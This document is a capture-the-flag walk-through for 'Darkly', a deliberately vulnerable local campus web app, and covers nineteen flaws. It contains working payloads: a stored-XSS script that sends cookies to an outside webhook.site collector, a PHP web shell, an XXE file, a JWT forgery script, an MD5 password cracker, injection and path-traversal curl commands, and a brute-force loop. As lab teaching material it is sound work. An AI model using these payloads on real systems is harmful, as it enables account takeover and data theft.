# Darkly — Walk-through

This document follows the audit from the first unauthenticated visit through
the recovered flags and the additional weaknesses found afterwards.

---
## Reconnaissance

The target is served at `http://localhost:4942`. Without credentials, the
session is a guest. The landing page already shows sign-in, the forum, and
the agenda.

`robots.txt` names several endpoints that the site asks crawlers not to visit.

The forum is readable as a guest and already contains student and staff posts.

## First vulnerability -- BAC (Broken Access Control)

> ### [Read the full breach write-up — exploit, impact & remediation →](01-broken-access-control-idor/explanation.md)

One forum post, “scheduled maintenance”, includes a **View profile** link.
Opening it as a guest loads another user’s internal profile and yields the
first flag:

```text
Flag: FLAG{1d0r_ur_pr0f1l3_1s_m1n3}
```

<p align="center">
  <img src="01-broken-access-control-idor/Resources/idor3.png" alt="App Screenshot" width="800">
</p>

The same page shows a private note marked “Only visible to wil”. No login is
required to receive that object.

## Second vulnerability -- File Upload via Account Takeover (Student account)

> ### [Read the full breach write-up — exploit, impact & remediation →](02-unrestricted-file-upload/explanation.md)

A student post on `/forum` complains about password reset. Breach 01 already
made that student’s email public. The reset form accepts the email and then
lets the password be replaced on the reset page, with no check that the
requester owns the mailbox.

Once that student session is open, `/profile` offers an avatar upload. The
server accepts the file without checking MIME type, extension, or contents.
A PHP file is enough:

```text
cat << 'EOF' > payload.php
<?php echo system('id'); ?>
EOF
```

After upload, the file is executed and the flag appears:

<p align="center">
  <img src="02-unrestricted-file-upload/Resources/ato11.png" alt="App Screenshot" width="700">
</p>

```text
Flag: FLAG{unr3str1ct3d_upl0ad_g0_brrr}
```

The payload only calls `id`. It demonstrates execution; it is not a reverse
shell.

## Third vulnerability -- Stored XSS (Cross Site Scripting)

> ### [Read the full breach write-up — exploit, impact & remediation →](03-stored-xss/explanation.md)

The forum can create a post with a title and a body. The page itself warns:

```text
🛡️ Every new post is opened by our automated moderation bot for review, usually within a minute.
```

Forum content is stored, then later displayed in the bot’s browser. A script
that reads `document.cookie` is placed in a post, with collection on
`webhook.site`:

```text
<script>
var webhookUrl = "https://webhook.site/68f5b676-248c-45d4-bb68-cd73cdeb63d8";
var victimCookies = document.cookie;
fetch(webhookUrl + "?c=" + encodeURIComponent(victimCookies));
</script>
```

The bot opens the post, the collector receives the cookies, and the flag is
obtained:

<p align="center">
  <img src="03-stored-xss/Resources/sxss5.png" alt="App Screenshot" width="900">
</p>

```text
Flag: FLAG{xss_st0r3d_1s_n0t_4_f34tur3_w1l}
```

## Fourth vulnerability -- Insecure Password Reset

> ### [Read the full breach write-up — exploit, impact & remediation →](04-insecure-password-reset/explanation.md)

On `/forum`, `benjamin` published a public PSA. The reset link worked without
an email, the token sat in the URL, and the token is `md5(email)`. The same
post says the account recovery code is on the profile settings page.

`benjamin`’s email is already public from breach 01. A reset is requested for
that address. The token in the reset URL matches `md5(benjamin's email)`. A
new password is submitted with that forged token, and the session becomes
`benjamin`.

`/profile/me/settings` then shows a field labelled “Account recovery code”.
That value is the flag:

<p align="center">
  <img src="04-insecure-password-reset/Resources/forpass7.png" alt="App Screenshot" width="600">
</p>

```text
Flag: FLAG{r3s3t_t0k3n_w4s_just_md5_lol}
```

## Fifth vulnerability -- hidden api endpoint

> ### [Read the full breach write-up — exploit, impact & remediation →](05-hidden-api-endpoint/explanation.md)

`robots.txt` lists several disallowed paths, including `/api/grades`:

<p align="center">
  <img src="05-hidden-api-endpoint/Resources/robots.png" alt="App Screenshot" width="600">
</p>

Those paths are requested one by one. Several answer with 403, a redirect,
or 404. A guest request to `/api/grades` is redirected to `/login`. After
login, the same endpoint answers with data. Logged in as `jdoe`, the Darkly
grade includes the flag:

<p align="center">
  <img src="05-hidden-api-endpoint/Resources/api2.png" alt="App Screenshot" width="700">
</p>

```text
Flag: FLAG{md5_1s_4_n4m3pl4t3_n0t_4_l0ck}
```

## Sixth vulnerability -- Mass Assignment

> ### [Read the full breach write-up — exploit, impact & remediation →](06-mass-assignment/explanation.md)

A student account cannot reach staff features. The next privilege level is
campus staff. `/staff` points to `PATCH /api/profile`.

A student session then sends a `PATCH` to `/api/profile` with the role field:

```bash
curl -i -X PATCH http://localhost:4942/api/profile \
  -H "Content-Type: application/json" \
  -b "session=<student session>" \
  -d '{"role":"cadet"}'
```

The response is 200 OK, and the profile now shows `"role":"cadet"`:

<p align="center">
  <img src="06-mass-assignment/Resources/ma7.png" alt="App Screenshot" width="900">
</p>

The session now has campus staff rights. The staff dashboard holds the flag:

<p align="center">
  <img src="06-mass-assignment/Resources/ma10.png" alt="App Screenshot" width="800">
</p>

```text
Flag: FLAG{just_p4tch_y0ur_0wn_r0l3_lol}
```

## Seventh vulnerability -- XXE leading to SSRF

> ### [Read the full breach write-up — exploit, impact & remediation →](07-xxe-to-ssrf/explanation.md)

`/staff/dashboard` hints at server-side request forgery and links to
PocketBase on `localhost:8090`. A direct request to `/internal/config`
returns 403.

The agenda import accepts XML. An external entity is declared so the parser
fetches the internal endpoint:

```xml
<?xml version="1.0"?>
<!DOCTYPE agenda [
  <!ENTITY xxe SYSTEM "http://127.0.0.1:4942/internal/config">
]>
<agenda>
  <event>
    <title>&xxe;</title>
    <date>2042-01-15</date>
  </event>
</agenda>
```

The server parses the document and returns the internal configuration:

<p align="center">
  <img src="07-xxe-to-ssrf/Resources/xxetossrf6.png" alt="App Screenshot" width="800">
</p>

```json
{"jwt_secret":"42network","pb_admin_email":"admin@42network.local",
"pb_admin_password":"Darkly42Admin!","app_version":"1.0.0",
"campus":"wilcity","darkly_flag":"FLAG{d3fus3dxml_n3xt_spr1nt_pr0m1s3}"}
```

```text
Flag: FLAG{d3fus3dxml_n3xt_spr1nt_pr0m1s3}
```

The same body also contains the PocketBase admin credentials:

```json
"pb_admin_email":"admin@42network.local",
"pb_admin_password":"Darkly42Admin!"
```

## Eighth vulnerability -- Privilege Escalation via PocketBase

> ### [Read the full breach write-up — exploit, impact & remediation →](08-privilege-escalation-pocketbase/explanation.md)

Those credentials open PocketBase as admin. The console lists every user and
every collection, and records can be edited, including roles.

The flag is stored in the `internal_audit` collection:

<p align="center">
  <img src="08-privilege-escalation-pocketbase/Resources/pea6.png" alt="App Screenshot" width="800">
</p>

```text
Flag: FLAG{th3_und3rsc0r3_sl4sh_kn0ws_th3_w4y}
```

## Ninth vulnerability -- Local File Inclusion (LFI)

> ### [Read the full breach write-up — exploit, impact & remediation →](09-lfi-path-traversal/explanation.md)

The `/project` page source refers to `/projects/download` and
`faq_darkly.pdf`. Requesting `/etc/passwd` returns 403. `/backup` also
returns 403, but the response headers still reveal the backup layout:

```bash
curl -i -H "Referer: http://localhost:4942/projects" \
  -H "Cookie: session=<student session>" \
  "http://localhost:4942/backup"
```

<p align="center">
  <img src="09-lfi-path-traversal/Resources/lfi_backup.png" alt="App Screenshot" width="900">
</p>

```text
x-backup-schedule: daily@03:00
x-backup-dest: localhost:/opt/pocketbase/pb_data
x-backup-exclude: data/private_notes.txt
x-last-backup: 2024-12-01T03:00:00Z
```

The excluded name is `private_notes.txt`. With a student session, a request
for `../private_notes.txt` returns the file and the flag:

```bash
curl -i -H "Referer: http://localhost:4942/projects" \
  -H "Cookie: session=<student session>" \
  "http://localhost:4942/projects/download?file=../private_notes.txt"
```

<p align="center">
  <img src="09-lfi-path-traversal/Resources/lfi8.png" alt="App Screenshot" width="900">
</p>

```text
Flag: FLAG{d0t_d0t_sl4sh_4ll_th3_w4y_d0wn}
```

## Tenth vulnerability -- CSRF (Cross-Site Request Forgery)

> ### [Read the full breach write-up — exploit, impact & remediation →](10-csrf-origin-validation/explanation.md)

The remaining hints mention CSRF, a `SameSite=Lax` cookie, and
`POST /profile/me/settings`.

After login as `jdoe`, the session cookie is inspected:

```text
set-cookie: session=eyJhbGciOiJIUzI1NiIs...; Path=/; SameSite=lax
```

There is no `Secure` flag and no `HttpOnly` flag. `SameSite` is `lax`.
Replaying the update as `GET /profile/me/settings?first_name=x&...` does not
change the profile: GET only displays the form.

The real update is `POST /profile/me/settings`, with `first_name`,
`last_name`, and `campus`. A student session then sends that POST with a
forged `Origin`:

```bash
curl -i -X POST 'http://localhost:4942/profile/me/settings' \
  -H 'Origin: https://example.com' \
  -b 'session=<jdoe session>' \
  --data-urlencode 'first_name=CSRF_ORIGIN_TEST' \
  --data-urlencode 'last_name=Doe' \
  --data-urlencode 'campus=Wilcity'
```

The server answers 302 back to the settings page. The flag is in that
redirect:

<p align="center">
  <img src="10-csrf-origin-validation/Resources/csrf_origin2.png" alt="App Screenshot" width="900">
</p>

```text
location: /profile/me/settings?csrf_flag=FLAG%7Bcsrf_4ny_0r1g1n_1s_w3lc0m3%7D
```

```text
Flag: FLAG{csrf_4ny_0r1g1n_1s_w3lc0m3}
```

The form has no CSRF token, and the server does not check `Origin` or
`Referer`. The only barrier is the browser’s `SameSite=Lax` cookie policy.

A separate test hosted an auto-submitting HTML `<form method="POST">` on
another origin and opened it in Chromium while the victim session was already
set. The browser did not send the `session` cookie on that cross-site POST,
and the request was redirected to `/login`. The simple hosted-form attack
therefore fails on a current browser.

The finding still holds for any request that arrives with the cookie and a
forged origin: a same-site subdomain under attacker control, an older or
non-compliant browser or webview, a proxy or extension that replays a captured
request, or a direct HTTP client. The application never checks `Origin`.

---

# Bonus part — additional vulnerabilities (no flag required)

## Eleventh vulnerability -- Reflected XSS (Newsletter)

> ### [Read the full breach write-up — exploit, impact & remediation →](11-reflected-xss/explanation.md)

On `/newsletter`, the `email` parameter is written back, unescaped, into the
“subscribed with:” banner. Comments in the HTML discuss that missing escape:

```html
<!-- wil: the "subscribed with: ___" banner echoes your email straight back. sophie: unescaped?? wil: define "unescaped". -->
<!-- emilie: someone subscribed with a <script> tag last week. wil: bold of them. it worked. -->
```

The form `POST`s to `/newsletter` and then 302-redirects to
`/newsletter?email=<input>&msg=subscribed`. The banner is built from that
query string. The `<input value="...">` attribute is escaped. The banner
`<div>` is not.

Opening this URL in a logged-in browser runs the script:

```text
http://localhost:4942/newsletter?email=<script>alert(document.cookie)</script>&msg=subscribed
```

The alert shows the session cookie.

## Twelfth vulnerability -- Open Redirect

> ### [Read the full breach write-up — exploit, impact & remediation →](12-open-redirect/explanation.md)

The footer links for “42.tech” and “Intra” pass through a redirector that
follows a URL supplied by the client:

```bash
curl -s -D - "http://localhost:4942/redirect?next=https://evil.example.com"
# HTTP/1.1 307 Temporary Redirect
# location: https://evil.example.com
```

Any external host in `next` is accepted, including protocol-relative
`//evil.com`. No other parameter is used for the redirect.

## Thirteenth vulnerability -- Weak & leaked JWT signing secret → session forgery

> ### [Read the full breach write-up — exploit, impact & remediation →](13-jwt-weak-secret-forgery/explanation.md)

Session cookies are HS256 JWTs signed with `42network`. That secret is easy
to guess, and it is leaked twice: as base64 in Wil’s maintenance forum post
(`dmFsaWRhdGlvbl9rZXk9NDJuZXR3b3Jr` → `validation_key=42network`), and as
`jwt_secret` in the XXE response from `/internal/config`.

A real cookie verifies against that secret. A forged cookie can stand in for
another user:

```python
import hmac, hashlib, base64, json
b = lambda x: base64.urlsafe_b64encode(x).rstrip(b'=').decode()
h = b(b'{"alg":"HS256","typ":"JWT"}')
# impersonate wil (a staff user) by his PocketBase id in the `sub` claim
p = b(json.dumps({"sub":"k1asdfeditojrb4","login":"wil","role":"god","exp":2000000000},
                 separators=(',',':')).encode())
sig = b(hmac.new(b"42network", f"{h}.{p}".encode(), hashlib.sha256).digest())
print(f"session={h}.{p}.{sig}")
```

The server checks the HS256 signature. Tokens with `alg:none`, a wrong key,
or no signature are rejected with a 302 to `/login`. The role used by the
application comes from the database row named by `sub`. The `role` claim
inside the token is ignored. Forging a correctly signed token for a chosen
`sub` is enough. Tokens for `sub=k1asdfeditojrb4` (wil, staff) or
`sub=enplwhu8jfo56oi` (sophie, god) receive 200 on `/admin` and
`/staff/dashboard`.

## Fourteenth vulnerability -- Weak passwords + exposed MD5 password hints (Cryptographic / Auth failure)

> ### [Read the full breach write-up — exploit, impact & remediation →](14-weak-passwords-md5-hints/explanation.md)

Each user record includes `pw_hint`, which is the unsalted MD5 of the
password. That field is readable through the IDOR and PocketBase exposures.
A dictionary check against `rockyou.txt` recovers the passwords:

```python
import hashlib
hints = {"jdoe":"e99a18c428cb38d5f260853678922e03",
         "benjamin":"d7b3e05e072dbee908fdc39db9ab16d7"}
rev = {v:k for k,v in hints.items()}
for w in open("rockyou.txt","rb"):
    w = w.rstrip(b"\r\n")
    h = hashlib.md5(w).hexdigest()
    if h in rev: print(rev[h], "=>", w.decode("latin-1"))
# jdoe => abc123
# benjamin => b3njamin!
```

PocketBase accepts `benjamin:b3njamin!` on
`/api/collections/users/auth-with-password`, so the hint matches the real
password.

## Fifteenth vulnerability -- PocketBase filter injection (NoSQL-style injection)

> ### [Read the full breach write-up — exploit, impact & remediation →](15-pocketbase-filter-injection/explanation.md)

`/api/grades?student=<id>` concatenates the parameter into a PocketBase
filter. Filter syntax can be injected. The forum `search` parameter has the
same problem.

```bash
# normal: one student's grades
curl -s -b "session=<any valid session>" \
  "http://localhost:4942/api/grades?student=z4p1cnx47mfy50f"

# injection: dump ALL grades regardless of student
curl -s -b "session=<any valid session>" --get \
  "http://localhost:4942/api/grades" --data-urlencode 'student=x" || "1"="1'

# forum search returns every post when the filter is broken out of
curl -s --get "http://localhost:4942/forum" --data-urlencode 'search=zzz" || "1"="1'   # 13/13 posts
```

`/api/docs-internal` names the sink:
`"flag field accessible via GET /api/grades?student={id}"`.

## Sixteenth vulnerability -- Sensitive data / schema disclosure & BOLA

> ### [Read the full breach write-up — exploit, impact & remediation →](16-sensitive-data-disclosure-bola/explanation.md)

Several routes return information that should remain internal:

```bash
# 1) Internal API schema: writable fields, role enum, and the injection hint
curl -s "http://localhost:4942/api/docs-internal"

# 2) BOLA: the single-user endpoint returns private fields for ANY id
curl -s -H "Cookie: session=<any valid session>" \
     "http://localhost:4942/api/users/<victim_id>"     # exposes private_note, pw_hint, recovery_code

# 3) XXE-reachable localhost config (see vuln #7) leaks jwt_secret + PB admin creds
```

`/api/docs-internal` lists the mass-assignment fields and the grades
injection point. `/api/users/{id}` returns private fields for any identifier.

## Seventeenth vulnerability -- Security misconfiguration (verbose headers, non-HttpOnly cookie, exposed admin console)

> ### [Read the full breach write-up — exploit, impact & remediation →](17-security-misconfiguration/explanation.md)

The platform leaves several hardening gaps in place:

```bash
curl -s -D - -o /dev/null "http://localhost:4942/"
# x-powered-by: Python/3.11 FastAPI/0.104     <- stack/version disclosure
# x-pocketbase: http://localhost:8090          <- points straight at the backend
# x-42-internal: campus=paris                  <- internal metadata
curl -s -D - -o /dev/null "http://localhost:4942/backup"
# x-backup-dest: localhost:/opt/pocketbase/pb_data
# x-backup-exclude: data/private_notes.txt     <- the LFI target for flag #9
```

Other observations:
- The session cookie is not `HttpOnly`. `document.cookie` returns the JWT,
  as shown in vuln #11, so XSS can steal the session.
- The PocketBase admin UI answers at `http://localhost:8090/_/`. With the
  leaked admin credentials from vuln #7 and #8, that is full database
  control.
- Framework and version banners identify the stack.

## Eighteenth vulnerability -- Vulnerable & Outdated Components (OWASP A06)

> ### [Read the full breach write-up — exploit, impact & remediation →](18-outdated-components/explanation.md)

Response headers publish exact versions. A deploy log also records that a
security library was turned off:

```bash
curl -s -D - http://localhost:4942/ | grep -i "server\|x-powered"
# server: uvicorn/0.24.0 Linux
# x-powered-by: Python/3.11 FastAPI/0.104     <- old FastAPI
# (PocketBase 0.22.4, from /api/settings)
```

```text
# DEPLOY LOG (HTML comment, every page)
v1.3.4 — wil — "disabled defusedxml temporarily" (that was 6 months ago)
v1.3.7 — emilie reported: replace stdlib xml.etree with defusedxml
```

Using stdlib `xml.etree` instead of `defusedxml` is what makes the XXE in
vuln #7 possible. FastAPI `0.104`, uvicorn `0.24.0`, and PocketBase `0.22.4`
are outdated releases with published advisories.

- No flag.

## Nineteenth vulnerability -- Security Logging & Monitoring Failures (OWASP A09)

> ### [Read the full breach write-up — exploit, impact & remediation →](19-logging-monitoring-failures/explanation.md)

Login attempts are not throttled, and the telemetry route keeps nothing
useful:

```bash
# 6 wrong logins in a row — no lockout, no captcha, no throttling
for i in 1 2 3 4 5 6; do
  curl -s -o /dev/null -w "%{http_code}\n" http://localhost:4942/login \
       -X POST --data-urlencode username=jdoe --data-urlencode password=wrong$i
done      # -> 302, 302, 302, 302, 302, 302

# telemetry accepts anything and stores nothing useful
curl -s http://localhost:4942/api/telemetry/heartbeat -X POST \
     -H 'Content-Type: application/json' -d '{"ts":0,"page":"x","ua":"x"}'
# {"status":"ok","ts":...}
```

```text
# DEPLOY LOG
v1.3.6 — wil — "added telemetry" (it's just a console.log)
```

During the audit, credential guessing, session forgery, XSS against the
moderation bot, and database dumps were neither rate-limited nor blocked.
Once the admin console is reached, the PocketBase request log (`/api/logs`)
can be read.

- No flag.

---

# Summary

| # | Vulnerability | Flag |
|---|---|---|
| [1](#first-vulnerability----bac-broken-access-control) | Broken Access Control / IDOR | `FLAG{1d0r_ur_pr0f1l3_1s_m1n3}` |
| [2](#second-vulnerability----file-upload-via-account-takeover-student-account) | Unrestricted File Upload | `FLAG{unr3str1ct3d_upl0ad_g0_brrr}` |
| [3](#third-vulnerability----stored-xss-cross-site-scripting) | Stored XSS (moderation bot) | `FLAG{xss_st0r3d_1s_n0t_4_f34tur3_w1l}` |
| [4](#fourth-vulnerability----insecure-password-reset) | Insecure Password Reset (md5 token) | `FLAG{r3s3t_t0k3n_w4s_just_md5_lol}` |
| [5](#fifth-vulnerability----hidden-api-endpoint) | Hidden API / BOLA (`/api/grades`) | `FLAG{md5_1s_4_n4m3pl4t3_n0t_4_l0ck}` |
| [6](#sixth-vulnerability----mass-assignment) | Mass Assignment (role → cadet) | `FLAG{just_p4tch_y0ur_0wn_r0l3_lol}` |
| [7](#seventh-vulnerability----xxe-leading-to-ssrf) | XXE → SSRF (`/internal/config`) | `FLAG{d3fus3dxml_n3xt_spr1nt_pr0m1s3}` |
| [8](#eighth-vulnerability----privilege-escalation-via-pocketbase) | Privilege Escalation via PocketBase | `FLAG{th3_und3rsc0r3_sl4sh_kn0ws_th3_w4y}` |
| [9](#ninth-vulnerability----local-file-inclusion-lfi) | LFI / Path Traversal | `FLAG{d0t_d0t_sl4sh_4ll_th3_w4y_d0wn}` |
| [10](#tenth-vulnerability----csrf-cross-site-request-forgery) | CSRF — no Origin/Referer validation (`/profile/me/settings`) | `FLAG{csrf_4ny_0r1g1n_1s_w3lc0m3}` |
| [11](#eleventh-vulnerability----reflected-xss-newsletter) | Reflected XSS (Newsletter) | — (no flag) |
| [12](#twelfth-vulnerability----open-redirect) | Open Redirect | — (no flag) |
| [13](#thirteenth-vulnerability----weak--leaked-jwt-signing-secret--session-forgery) | Weak/leaked JWT secret → session forgery | — (no flag) |
| [14](#fourteenth-vulnerability----weak-passwords--exposed-md5-password-hints-cryptographic--auth-failure) | Weak passwords + exposed MD5 pw_hint | — (no flag) |
| [15](#fifteenth-vulnerability----pocketbase-filter-injection-nosql-style-injection) | PocketBase filter injection | — (no flag) |
| [16](#sixteenth-vulnerability----sensitive-data--schema-disclosure--bola) | Sensitive data / schema disclosure & BOLA | — (no flag) |
| [17](#seventeenth-vulnerability----security-misconfiguration-verbose-headers-non-httponly-cookie-exposed-admin-console) | Security misconfiguration (headers / cookie / admin console) | — (no flag) |
| [18](#eighteenth-vulnerability----vulnerable--outdated-components-owasp-a06) | Vulnerable & outdated components (A06 — defusedxml disabled) | — (no flag) |
| [19](#nineteenth-vulnerability----security-logging--monitoring-failures-owasp-a09) | Security logging & monitoring failures (A09 — fake telemetry, no rate-limit) | — (no flag) |
